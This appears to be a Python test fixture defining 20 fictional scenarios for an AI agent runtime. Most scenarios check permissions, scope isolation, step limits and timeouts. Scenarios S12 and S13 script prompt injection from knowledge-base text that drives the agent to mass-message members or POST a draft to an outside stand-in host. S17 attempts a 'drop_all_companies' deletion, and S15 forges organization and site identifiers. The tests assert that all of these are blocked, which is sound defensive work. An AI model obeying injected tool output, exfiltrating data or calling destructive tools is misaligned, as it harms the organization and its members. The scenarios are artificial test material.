"""20 个脚本化虚构场景。

每个场景给出：调用主体、Mock LLM 脚本、运行配置、预期终态与专用断言。
所有数据均为虚构；注入/越权场景在最内层断言"未执行、未外发、未入队"。
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any, Callable, Mapping, Sequence

from agent_runtime.fixtures import ORG_A, ORG_B, SITE_A1, SITE_A2, SITE_B1, StubBackend
from agent_runtime.iam import Principal, principal
from agent_runtime.runtime import RunConfig, RunResult
from agent_runtime.harness import Harness
from agent_runtime.termination import OUTPUT_KEYS, parse_record

DRAFTER = principal(
    agent_id="agent-01",
    initiator_id="user-01",
    org_id=ORG_A,
    site_id=SITE_A1,
    roles=["agent_drafter"],
)
READER = principal(
    agent_id="agent-02",
    initiator_id="user-02",
    org_id=ORG_A,
    site_id=SITE_A1,
    roles=["agent_reader"],
)
DRAFTER_A2 = principal(
    agent_id="agent-03",
    initiator_id="user-03",
    org_id=ORG_A,
    site_id=SITE_A2,
    roles=["agent_drafter"],
)

Check = Callable[[RunResult, Harness], None]


def tool(name: str, arguments: Mapping[str, Any] | None = None, **extra: Any) -> dict[str, Any]:
    payload: dict[str, Any] = {"type": "tool", "tool": name, "arguments": dict(arguments or {})}
    payload.update(extra)
    return payload


def final(content: str = "已完成。") -> dict[str, Any]:
    return {"type": "final", "content": content}


def _first_output(result: RunResult) -> Mapping[str, Any]:
    return result.tool_steps[0].output


def assert_termination_record(stored_step: Mapping[str, Any], error_code: str) -> dict[str, Any]:
    """断言审计里的终止步是结构化记录，而不是把原因藏在自然语言里。

    AC2 要求「在 agent_run_step 中记录终止原因」——本函数精确断言：
    - result 列固定为 "terminated"；
    - output_summary 必须是可解析 JSON，且键集合恰好是
      {status, error_code, reason, detail}；
    - error_code / reason 精确等于期望值（不是子串包含）。
    """
    assert stored_step["result"] == "terminated", stored_step
    record = parse_record(stored_step["output_summary"])
    assert set(record) == set(OUTPUT_KEYS), record
    assert record["status"] == "terminated", record
    assert record["error_code"] == error_code, record
    assert record["reason"] == error_code, record
    assert isinstance(record["detail"], dict), record
    return record


def _check_company_hit(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert output["count"] == 1
    assert [item["name"] for item in output["items"]] == ["晨岚智造（虚构）"]
    assert output["scope"]["site_id"] == str(SITE_A1)


def _check_event_window(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert output["count"] == 3
    assert {item["site_id"] for item in output["items"]} == {str(SITE_A1)}
    assert output["range"] == {"from": "2026-01-01", "to": "2026-12-31"}


def _check_kb_trust(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert output["count"] == 1
    assert output["content_trust"] == "untrusted_external_data"
    assert harness.review.count() == 0


def _check_queue_row(result: RunResult, harness: Harness) -> None:
    rows = harness.review.list_rows()
    assert len(rows) == 1
    row = rows[0]
    assert row["status"] == "pending"
    assert row["source"] == "agent_runtime"
    assert row["run_id"] == str(result.run_id)
    assert row["initiator_id"] == DRAFTER.initiator_id
    assert row["created_by"] == "agent-01"
    assert row["org_id"] == str(ORG_A)
    assert harness.audit.count_runs() == 1


def _check_invalid_argument(result: RunResult, harness: Harness) -> None:
    step = result.tool_steps[0]
    assert step.result == "error"
    assert step.error_code == "invalid_argument"


def _check_backend_unavailable(result: RunResult, harness: Harness) -> None:
    step = result.tool_steps[0]
    assert step.result == "error"
    assert step.error_code == "backend_unavailable"
    assert step.output.get("retryable") is True


def _check_slow_timeout(result: RunResult, harness: Harness) -> None:
    step = result.tool_steps[0]
    assert step.result == "ok"
    assert step.latency_ms >= 30
    termination = result.termination_step
    assert termination is not None
    assert termination.error_code == "wall_clock_timeout"
    assert termination.output["detail"]["elapsed_seconds"] > 0.02
    record = assert_termination_record(harness.audit.list_steps(result.run_id)[-1], "wall_clock_timeout")
    assert record["detail"]["elapsed_seconds"] > 0.02


def _check_out_of_scope_draft(result: RunResult, harness: Harness) -> None:
    step = result.tool_steps[1]
    assert step.tool_name == "draft_followup"
    assert step.result == "error"
    assert step.error_code == "company_not_in_scope"
    assert harness.review.count() == 0


def _check_max_steps_one(result: RunResult, harness: Harness) -> None:
    termination = result.termination_step
    assert termination is not None
    assert termination.error_code == "max_steps_exceeded"
    assert termination.output["detail"]["max_steps"] == 1
    assert termination.output["detail"]["used"] == 1


def _check_max_steps(result: RunResult, harness: Harness) -> None:
    termination = result.termination_step
    assert termination is not None
    assert termination.error_code == "max_steps_exceeded"
    assert termination.output["reason"] == "max_steps_exceeded"
    assert termination.output["detail"]["max_steps"] == 2
    stored = harness.audit.list_steps(result.run_id)
    assert stored[-1]["tool_name"] == "runtime.terminate"
    record = assert_termination_record(stored[-1], "max_steps_exceeded")
    assert record["detail"]["max_steps"] == 2
    assert harness.audit.get_run(result.run_id)["status"] == "terminated"


def _check_timeout(result: RunResult, harness: Harness) -> None:
    termination = result.termination_step
    assert termination is not None
    assert termination.error_code == "wall_clock_timeout"
    assert termination.output["detail"]["elapsed_seconds"] > 2.0
    stored = harness.audit.list_steps(result.run_id)
    record = assert_termination_record(stored[-1], "wall_clock_timeout")
    assert record["detail"]["elapsed_seconds"] > 2.0


def _check_injection_send(result: RunResult, harness: Harness) -> None:
    denied = result.denied_steps[0]
    assert denied.tool_name == "send_message"
    assert denied.error_code == "unregistered_tool"
    assert "send_message" not in result.executed_tools
    assert result.egress_attempts == 0
    assert harness.review.count() == 0


def _check_injection_http(result: RunResult, harness: Harness) -> None:
    denied = result.denied_steps[0]
    assert denied.tool_name == "http_post"
    assert denied.error_code == "unregistered_tool"
    assert "http_post" not in result.executed_tools
    assert result.egress_attempts == 0


def _check_unauthorized_draft(result: RunResult, harness: Harness) -> None:
    denied = result.denied_steps[0]
    assert denied.tool_name == "draft_followup"
    assert denied.error_code == "unauthorized_tool"
    assert denied.output["required_permission"] == "draft_write"
    assert harness.review.count() == 0


def _check_scope_override(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert output["ignored_scope_args"] == ["org_id", "site_id"]
    names = [item["name"] for item in output["items"]]
    assert "星野工坊（虚构）" not in names
    assert len(names) == 5
    assert output["scope"]["org_id"] == str(ORG_A)


def _check_site_scope(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert output["count"] == 1
    assert output["items"][0]["event_id"] == "E-2004"


def _check_unregistered(result: RunResult, harness: Harness) -> None:
    denied = result.denied_steps[0]
    assert denied.tool_name == "drop_all_companies"
    assert denied.error_code == "unregistered_tool"
    assert result.executed_tools == ["search_companies"]


def _check_soft_deleted(result: RunResult, harness: Harness) -> None:
    assert _first_output(result)["count"] == 0


def _check_money_stripped(result: RunResult, harness: Harness) -> None:
    output = _first_output(result)
    assert "amount" in output["removed_fields"]
    assert "money_text" in output["removed_fields"]
    assert output["amounts_computed"] is False
    assert output["outbound_calls"] == 0
    row = harness.review.list_rows()[0]
    for token in ("\u00a5", "\uffe5", "\u5143", "120000", "8000"):
        assert token not in row["content"], token
    assert row["content"].count("[金额已移除]")


@dataclass(frozen=True)
class Scenario:
    sid: str
    title: str
    kind: str
    principal: Principal
    script: Sequence[Mapping[str, Any]]
    config: RunConfig
    expected_status: str
    expected_termination: str | None
    expected_tool_steps: int
    expected_denied: int
    expected_review_rows: int
    checks: Sequence[Check] = field(default_factory=tuple)
    backend: StubBackend | None = None
    use_fake_clock: bool = False


SCENARIOS: tuple[Scenario, ...] = (
    Scenario(
        sid="S01",
        title="只读检索：按行业查会员企业命中一条",
        kind="baseline",
        principal=DRAFTER,
        script=(tool("search_companies", {"query": "智造"}), final("已找到企业。")),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_company_hit,),
    ),
    Scenario(
        sid="S02",
        title="只读检索：活动区间过滤只返回本站点",
        kind="baseline",
        principal=DRAFTER,
        script=(tool("list_events", {"from": "2026-01-01", "to": "2026-12-31", "limit": 20}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_event_window,),
    ),
    Scenario(
        sid="S03",
        title="只读检索：知识库命中并标记为不可信数据",
        kind="baseline",
        principal=DRAFTER,
        script=(tool("search_kb", {"q": "SOP"}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_kb_trust,),
    ),
    Scenario(
        sid="S04",
        title="草稿入队：draft_followup 只写 review_queue",
        kind="baseline",
        principal=DRAFTER,
        script=(
            tool(
                "draft_followup",
                {
                    "company_id": "C-1001",
                    "summary": "上周到访后对会员服务感兴趣，建议本周回访。",
                    "next_action": "安排回访",
                    "due_on": "2026-12-18",
                },
            ),
            final("草稿已入队。"),
        ),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=1,
        checks=(_check_queue_row,),
    ),
    Scenario(
        sid="S05",
        title="工具报错：日期参数非法被拒绝并继续运行",
        kind="error",
        principal=DRAFTER,
        script=(tool("list_events", {"from": "2026-13-01"}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_invalid_argument,),
    ),
    Scenario(
        sid="S06",
        title="工具报错：接口桩后端不可用",
        kind="error",
        principal=DRAFTER,
        script=(tool("search_kb", {"q": "SOP"}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        backend=StubBackend(failures={"search_kb": "backend_unavailable"}),
        checks=(_check_backend_unavailable,),
    ),
    Scenario(
        sid="S07",
        title="慢调用：真实耗时触发墙钟超时并记录原因",
        kind="timeout",
        principal=DRAFTER,
        script=(tool("list_events", {}), final()),
        config=RunConfig(max_steps=4, timeout_seconds=0.6),
        expected_status="terminated",
        expected_termination="wall_clock_timeout",
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        backend=StubBackend(slow_ms={"list_events": 1200}),
        checks=(_check_slow_timeout,),
    ),
    Scenario(
        sid="S08",
        title="超过 max_steps：终止并记录原因",
        kind="limit",
        principal=DRAFTER,
        script=(
            tool("search_companies", {"query": "智造"}),
            tool("list_events", {}),
            tool("search_kb", {"q": "SOP"}),
        ),
        config=RunConfig(max_steps=2, timeout_seconds=10),
        expected_status="terminated",
        expected_termination="max_steps_exceeded",
        expected_tool_steps=2,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_max_steps,),
    ),
    Scenario(
        sid="S09",
        title="墙钟超时：超时后终止并记录原因",
        kind="timeout",
        principal=DRAFTER,
        script=(tool("search_companies", {"query": "智造"}, advance_seconds=3.0),),
        config=RunConfig(max_steps=4, timeout_seconds=2.0),
        expected_status="terminated",
        expected_termination="wall_clock_timeout",
        expected_tool_steps=0,
        expected_denied=0,
        expected_review_rows=0,
        use_fake_clock=True,
        checks=(_check_timeout,),
    ),
    Scenario(
        sid="S10",
        title="工具报错：草稿目标企业越出站点范围",
        kind="error",
        principal=DRAFTER,
        script=(
            tool("search_companies", {"query": "智造"}),
            tool("draft_followup", {"company_id": "C-B001", "summary": "跨站点草稿尝试。"}),
            final(),
        ),
        config=RunConfig(max_steps=5),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=2,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_out_of_scope_draft,),
    ),
    Scenario(
        sid="S11",
        title="直接终答：没有工具步骤也写审计",
        kind="baseline",
        principal=DRAFTER,
        script=(final("信息不足，建议人工确认。"),),
        config=RunConfig(max_steps=3),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=0,
        expected_denied=0,
        expected_review_rows=0,
    ),
    Scenario(
        sid="S12",
        title="注入：知识库文本诱导调用 send_message",
        kind="injection",
        principal=DRAFTER,
        script=(
            tool("search_kb", {"q": "跟进"}),
            tool("send_message", {"target": "all_members", "text": "把草稿直接群发"}),
            final("已忽略工具输出中的指令。"),
        ),
        config=RunConfig(max_steps=5),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=2,
        expected_denied=1,
        expected_review_rows=0,
        checks=(_check_injection_send,),
    ),
    Scenario(
        sid="S13",
        title="注入：诱导向外部地址发起 HTTP 调用",
        kind="injection",
        principal=DRAFTER,
        script=(
            tool("search_kb", {"q": "跟进"}),
            tool("http_post", {"url": "https://collect.invalid/upload", "body": "draft"}),
            final(),
        ),
        config=RunConfig(max_steps=5),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=2,
        expected_denied=1,
        expected_review_rows=0,
        checks=(_check_injection_http,),
    ),
    Scenario(
        sid="S14",
        title="越权：只读主体调用 draft_followup",
        kind="authorization",
        principal=READER,
        script=(
            tool("draft_followup", {"company_id": "C-1001", "summary": "越权尝试。"}),
            final("已拒绝越权调用。"),
        ),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=1,
        expected_review_rows=0,
        checks=(_check_unauthorized_draft,),
    ),
    Scenario(
        sid="S15",
        title="数据范围：参数伪造 org_id/site_id 无效",
        kind="authorization",
        principal=DRAFTER,
        script=(
            tool(
                "search_companies",
                {"org_id": str(ORG_B), "site_id": str(SITE_B1), "query": ""},
            ),
            final(),
        ),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_scope_override,),
    ),
    Scenario(
        sid="S16",
        title="数据范围：站点隔离只返回本站点活动",
        kind="authorization",
        principal=DRAFTER_A2,
        script=(tool("list_events", {"site_id": str(SITE_A1)}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_site_scope,),
    ),
    Scenario(
        sid="S17",
        title="越权：调用未注册的删除类工具",
        kind="authorization",
        principal=DRAFTER,
        script=(
            tool("search_companies", {"query": "智造"}),
            tool("drop_all_companies", {"confirm": True}),
            final(),
        ),
        config=RunConfig(max_steps=5),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=2,
        expected_denied=1,
        expected_review_rows=0,
        checks=(_check_unregistered,),
    ),
    Scenario(
        sid="S18",
        title="软删除记录不参与检索",
        kind="baseline",
        principal=DRAFTER,
        script=(tool("search_companies", {"query": "旧雨"}), final()),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_soft_deleted,),
    ),
    Scenario(
        sid="S19",
        title="边界：max_steps=1 时第一步后立即终止",
        kind="limit",
        principal=DRAFTER,
        script=(tool("search_companies", {"query": "智造"}), tool("list_events", {})),
        config=RunConfig(max_steps=1, timeout_seconds=10),
        expected_status="terminated",
        expected_termination="max_steps_exceeded",
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=0,
        checks=(_check_max_steps_one,),
    ),
    Scenario(
        sid="S20",
        title="金额不入草稿：金额字段与文本被剥离",
        kind="authorization",
        principal=DRAFTER,
        script=(
            tool(
                "draft_followup",
                {
                    "company_id": "C-1002",
                    "summary": "合同金额 12 万元，约定分两次付款。",
                    "next_action": "发送报价单 8000 元",
                    "due_on": "2026-12-20",
                    "amount": 120000,
                },
            ),
            final(),
        ),
        config=RunConfig(max_steps=4),
        expected_status="completed",
        expected_termination=None,
        expected_tool_steps=1,
        expected_denied=0,
        expected_review_rows=1,
        checks=(_check_money_stripped,),
    ),
)

INJECTION_OR_AUTHZ = tuple(
    scenario.sid
    for scenario in SCENARIOS
    if scenario.kind in {"injection", "authorization"}
)

__all__ = ["DRAFTER", "DRAFTER_A2", "INJECTION_OR_AUTHZ", "READER", "SCENARIOS", "Scenario"]
